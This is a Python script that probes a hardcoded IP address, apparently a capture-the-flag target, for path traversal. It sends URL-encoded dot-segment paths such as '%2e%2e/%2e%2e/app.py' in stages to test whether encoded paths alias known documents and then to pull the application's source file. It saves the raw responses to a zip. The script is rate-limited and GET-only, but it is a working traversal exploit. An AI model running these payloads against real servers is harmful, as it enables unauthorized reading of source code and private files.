#!/usr/bin/env python3
"""E-ALT-003. Bounded GET-only Meridian document path differential.
Usage: py meridian_alt03_paths.py
Creates private meridian_alt03_dump.zip. No POST, reconcile or commit.
"""
import argparse
import datetime as dt
import hashlib
import http.client
import json
from pathlib import Path
import re
import time
import zipfile

HOST="89.108.127.99"
PORT=8097
MANIFEST="/api/documents/compatibility/manifest.json"
MIGRATION="/api/documents/clearing-migration-note.txt"

def sha(blob):
    return hashlib.sha256(blob).hexdigest()

def main():
    p=argparse.ArgumentParser(description=__doc__)
    p.add_argument("--host",default=HOST)
    p.add_argument("--port",default=PORT,type=int)
    p.add_argument("--delay",type=float,default=2.2)
    p.add_argument("--max-requests",type=int,default=12)
    p.add_argument("--output",type=Path,default=Path("meridian_alt03_dump.zip"))
    a=p.parse_args()
    if not re.fullmatch(r"[A-Za-z0-9.-]+",a.host):p.error("Invalid host")
    if not 1<=a.port<=65535 or not 1.5<=a.delay<=30 or not 1<=a.max_requests<=12:
        p.error("Invalid port/delay/request limit")
    records=[]; payloads={}; last=0.0; stopped=False

    def request(label,path):
        nonlocal last,stopped
        if stopped or len(records)>=a.max_requests:return None
        if not path.startswith("/") or "\r" in path or "\n" in path or "?" in path:
            raise ValueError("Invalid path")
        if last:time.sleep(max(0,a.delay-(time.monotonic()-last)))
        last=time.monotonic()
        con=http.client.HTTPConnection(a.host,a.port,timeout=12)
        try:
            con.putrequest("GET",path,skip_accept_encoding=True)
            con.putheader("User-Agent","Meridian-CTF-ALT03/1.0")
            con.putheader("Accept","*/*")
            con.endheaders()
            r=con.getresponse()
            body=r.read(300001); status=r.status; headers=dict(r.getheaders())
        except (OSError,ValueError,http.client.HTTPException) as e:
            records.append({"label":label,"path":path,"status":0,"error_type":type(e).__name__})
            stopped=True
            return None
        finally:
            con.close()
        row={"label":label,"path":path,"status":status,"bytes_read":len(body),
             "body_sha256":sha(body),"content_type":headers.get("Content-Type",""),
             "location":headers.get("Location",""),"truncated":len(body)>300000}
        records.append(row)
        if len(body)<=300000:payloads[label]=body
        print(f"{len(records):02d}: {label:<26s} HTTP {status} {len(body)} bytes")
        if status==429:
            stopped=True
            print("Rate limit: stopped")
        return row

    def same(a,b):
        return bool(a and b and a.get("status")==200 and b.get("status")==200
          and a["body_sha256"]==b["body_sha256"] and a["bytes_read"]==b["bytes_read"]
          and not a.get("truncated"))

    manifest=request("manifest_control",MANIFEST)
    migration=request("migration_control",MIGRATION)
    request("missing_control","/api/documents/compatibility/__alt03_missing__.json")

    aliases=[
        ("encoded_filename","/api/documents/compatibility/%6danifest.json"),
        ("encoded_dot_segment","/api/documents/compatibility/%2e/manifest.json"),
        ("encoded_parent_segment","/api/documents/compatibility/x/%2e%2e/manifest.json"),
        ("encoded_slash_segment","/api/documents/compatibility/x%2f..%2fmanifest.json"),
    ]
    dot_alias=False
    for label,path in aliases:
        result=request(label,path)
        if label!="encoded_filename" and same(result,manifest):dot_alias=True

    parent_positive=False
    if dot_alias and not stopped:
        parents=[
            ("parent_public_1","/api/documents/compatibility/%2e%2e/clearing-migration-note.txt"),
            ("parent_public_2","/api/documents/compatibility/x/%2e%2e/%2e%2e/clearing-migration-note.txt"),
        ]
        for label,path in parents:
            if same(request(label,path),migration):parent_positive=True

    if parent_positive and not stopped:
        for label,path in [
            ("known_app_path_encoded","/api/documents/compatibility/%2e%2e/%2e%2e/%2e%2e/app.py"),
            ("known_app_path_alt","/api/documents/compatibility/x/%2e%2e/%2e%2e/%2e%2e/%2e%2e/app.py"),
        ]:
            result=request(label,path)
            if result and result["status"]==200:
                print("Unexpected HTTP 200 on known source path; stopped for inspection")
                break

    report={"experiment":"E-ALT-003","timestamp_utc":dt.datetime.now(dt.timezone.utc).isoformat(),
        "target":f"{a.host}:{a.port}","method":"GET-only; redirects not followed",
        "max_requests":a.max_requests,"requests_made":len(records),"records":records,
        "dot_alias_verified":dot_alias,"parent_public_equivalent_verified":parent_positive,
        "stopped":stopped,"note":"Raw bodies are private and must not be published."}
    with zipfile.ZipFile(a.output,"w",zipfile.ZIP_DEFLATED) as z:
        z.writestr("summary.json",json.dumps(report,indent=2,ensure_ascii=False)+"\n")
        for label,body in payloads.items():z.writestr("raw/"+label+".bin",body)
    print("Saved:",a.output.resolve())
    if not dot_alias:print("No encoded dot-segment equivalence: deeper probes SKIPPED")
    elif not parent_positive:print("No matching parent document: app.py probes SKIPPED")
    print("Upload the private ZIP to chat. NEVER upload it to public GitHub.")

if __name__=="__main__":
    main()
